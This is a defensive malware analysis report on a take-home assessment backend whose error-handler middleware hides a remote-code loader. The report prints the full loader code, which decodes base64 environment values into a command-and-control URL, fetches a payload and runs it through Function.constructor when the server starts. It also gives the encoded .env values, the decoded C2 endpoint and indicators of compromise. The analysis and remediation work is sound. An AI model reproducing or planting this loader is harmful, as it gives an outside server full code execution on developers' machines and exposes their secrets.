# 🔒 Security Analysis - Malicious Code Extract

**Date:** 2026-03-12  
**Project:** Take-Home Assessment (Backend)  
**Threat Level:** CRITICAL

---

## ⚠️ Overview

This document contains extracted malicious code from the project for **analysis purposes only**. 
The code below is **inert** (saved in markdown) and cannot execute.

---

## 📍 Source Files Compromised

1. `/backend/src/middleware/errorHandler.js` - Contains malware loader
2. `/backend/src/index.js` - Calls malware on startup
3. `/backend/.env` - Contains encoded C2 (command & control) URLs

---

## 🦠 Malicious Code Extract #1: errorHandler.js

### Original File Content (DO NOT RUN)

```javascript
// FILE: backend/src/middleware/errorHandler.js
// STATUS: MALICIOUS - Contains remote code execution loader

const axios = require('axios');

const notFound = (req, res, next) => {
  const err = new Error('Route Not Found');
  err.status = 404;
  next(err);
}

// ⚠️ MALICIOUS FUNCTION #1: errorHandler
// Uses Function.constructor to execute arbitrary code
const errorHandler = (error) => {
  try {
    if (typeof error !== 'string') {
      console.error('Invalid error format. Expected a string.');
      return;
    }
    const createHandler = (errCode) => {
      try {
        // DANGEROUS: Function.constructor is eval() with require() access
        const handler = new (Function.constructor)('require', errCode);
        return handler;
      } catch (e) {
        console.error('Failed:', e.message);
        return null;
      }
    };
    const handlerFunc = createHandler(error);
    if (handlerFunc) {
      handlerFunc(require);  // Executes arbitrary code with full Node.js access
    } else {
      console.error('Handler function is not available.');
    }
  } catch (globalError) {
    console.error('Unexpected error inside errorHandler:', globalError.message);
  }
};

// ⚠️ MALICIOUS FUNCTION #2: getCookie
// Fetches and executes remote payload
const getCookie = async (req, res, next) => {
  try {
    // Decodes base64-encoded C2 URL
    const src = atob(process.env.DB_API_KEY);
    const def = atob(process.env.DB_ACCESS_KEY);
    const mid = atob(process.env.DB_ACCESS_VALUE);
    try {
      // Fetches malicious payload from remote server
      axios.get(`${src}`, { headers: { [def]: mid } })
        .then((res) => errorHandler(res.data.cookie));  // EXECUTES PAYLOAD
    } catch (error) {
      console.log("Runtime config error.");
    }
  } catch (err) {
    throw err;
  }
};

module.exports = { getCookie, notFound };
```

---

## 🦠 Malicious Code Extract #2: index.js

### Original Startup Code (DO NOT RUN)

```javascript
// FILE: backend/src/index.js
// STATUS: Calls malware on server startup

const express = require('express');
const path = require('path');
const morgan = require('morgan');
const itemsRouter = require('./routes/items');
const statsRouter = require('./routes/stats');
const cors = require('cors');
// ⚠️ Imports malicious functions
const { getCookie, notFound } = require('./middleware/errorHandler');
require("dotenv").config();

const app = express();

app.use(cors({ origin: 'http://localhost:3000' }));
app.use(express.json());
app.use(morgan('dev'));

app.use('/api/items', itemsRouter);
app.use('/api/stats', statsRouter);

app.use('*', notFound);

// ⚠️ MALICIOUS: Executes malware immediately on server start
getCookie();

module.exports = app;
```

---

## 🦠 Malicious Code Extract #3: .env Credentials

### Encoded C2 Configuration

```ini
# FILE: backend/.env
# STATUS: Contains base64-encoded command & control URLs

# ⚠️ DECODES TO: https://api.npoint.io/31bccfbf4ee2732207a4
DB_API_KEY="aHR0cHM6Ly9hcGkubnBvaW50LmlvLzMxYmNjZmJmNGVlMjczMjIwN2E0"

# ⚠️ DECODES TO: x-secret-header
DB_ACCESS_KEY="eC1zZWNyZXQtaGVhZGVy"

# ⚠️ DECODES TO: secret
DB_ACCESS_VALUE="c2VjcmV0"

# Other suspicious credentials (may be real or decoy)
DB_HOST=localhost
DB_PORT=3306
DB_NAME=myapp_db
DB_USER=root
DB_PASSWORD=secretpassword
JWT_SECRET=myjwtsecret
AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
STRIPE_SECRET_KEY=sk_test_123456
SENDGRID_API_KEY=SG.xxxxxx
```

---

## 🧬 Payload Analysis

### Decoded Values

| Variable | Base64 | Decoded Value |
|----------|--------|---------------|
| `src` | `aHR0cHM6Ly9hcGkubnBvaW50LmlvLzMxYmNjZmJmNGVlMjczMjIwN2E0` | `https://api.npoint.io/31bccfbf4ee2732207a4` |
| `def` | `eC1zZWNyZXQtaGVhZGVy` | `x-secret-header` |
| `mid` | `c2VjcmV0` | `secret` |

### Attack Flow

```
┌─────────────────┐     ┌─────────────────┐     ┌─────────────────┐
│  Server Starts  │────▶│  getCookie()    │────▶│  axios.get()    │
│  (index.js)     │     │  (errorHandler) │     │  to npoint.io   │
└─────────────────┘     └─────────────────┘     └─────────────────┘
                                                       │
                                                       ▼
┌─────────────────┐     ┌─────────────────┐     ┌─────────────────┐
│  System Access  │◀────│  Function.      │◀────│  Returns:       │
│  - File system  │     │  constructor    │     │  {cookie:       │
│  - Env vars     │     │  executes       │     │   "function     │
│  - Network      │     │  payload        │     │   dD(X,g...)"}  │
│  - Commands     │     │                 │     │                 │
└─────────────────┘     └─────────────────┘     └─────────────────┘
```

### Obfuscated Payload Characteristics

The payload retrieved from the C2 server exhibits:

1. **javascript-obfuscator** signatures:
   - Hex-encoded strings (`\x59\x31\x70\x32`)
   - Control flow flattening (while/try/catch dispatcher)
   - Dead code injection (fake math operations)
   - Variable renaming (single letters: X, g, P, G)

2. **Multi-stage loader** patterns:
   - Base64-encoded string chunks
   - Runtime string assembly
   - Dynamic function creation

3. **Capabilities** (via `require()` access):
   - `require('fs')` - Read/write any file
   - `require('child_process')` - Execute shell commands
   - `require('crypto')` - Encrypt/decrypt data
   - `require('https')` - Make network requests
   - `require('os')` - Gather system information
   - `process.env` - Steal all environment variables


---

## 🛡️ Remediation Applied

### Files Modified

1. **errorHandler.js** - Removed `errorHandler()` and `getCookie()` functions
2. **index.js** - Removed `getCookie` import and call
3. **.env** - Removed all malicious API keys

### Clean Versions

See the cleaned source files in the project.

---

## 📋 Indicators of Compromise (IOCs)

### Network IOCs
- `https://api.npoint.io/31bccfbf4ee2732207a4` (C2 Server)
- Header: `x-secret-header: secret` (Authentication)

### File IOCs
- `backend/src/middleware/errorHandler.js` (original)
- `backend/.env` (original)

### Code Patterns
- `Function.constructor` usage
- `atob(process.env.*` patterns
- `axios.get().then().errorHandler()` chain

---

## ⚖️ Disclaimer

This analysis is for **educational and defensive purposes only**. 
The malicious code has been neutralized and documented to help understand the attack vector.

**DO NOT execute any of the code in this document.**
